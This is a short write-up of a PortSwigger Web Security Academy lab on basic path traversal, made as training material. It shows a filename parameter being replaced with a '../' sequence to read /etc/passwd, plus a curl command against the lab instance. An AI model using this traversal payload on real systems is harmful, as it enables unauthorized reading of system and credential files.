---
title: "Basic Path Traversal | PortSwigger"
description: >-
  Basic Path Traversal notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic Path Traversal

### File Path Traversal, Simple Case

{% embed URL="https://portswigger.net/web-security/file-path-traversal/lab-simple" %}

This lab presents a vulnerability of  path traversal  when displaying product images. /
To resolve this, simply access the contents of the **/etc/passwd** file.

The images are loaded using a **filename** parameter:

```bash
/image?filename=53.jpg
```

<figure><img src="../../.gitbook/assets/image (249).png" alt=""><figcaption></figcaption></figure>

By replacing this filename with a sequence that allows you to go back to the tree, you can target system files:

```bash
/image?filename=../../../../../etc/passwd
```

Example with **curl**:

{% code overflow="wrap" %}
```bash
curl 'https://0ae100b3030baaee8586042900fd00e8.web-security-academy.net/image?filename=../../../../../etc/passwd'
```
{% endcode %}

This payload displays the contents of the  passwd  file, thereby validating the lab.

<figure><img src="../../.gitbook/assets/image (250).png" alt=""><figcaption></figcaption></figure>
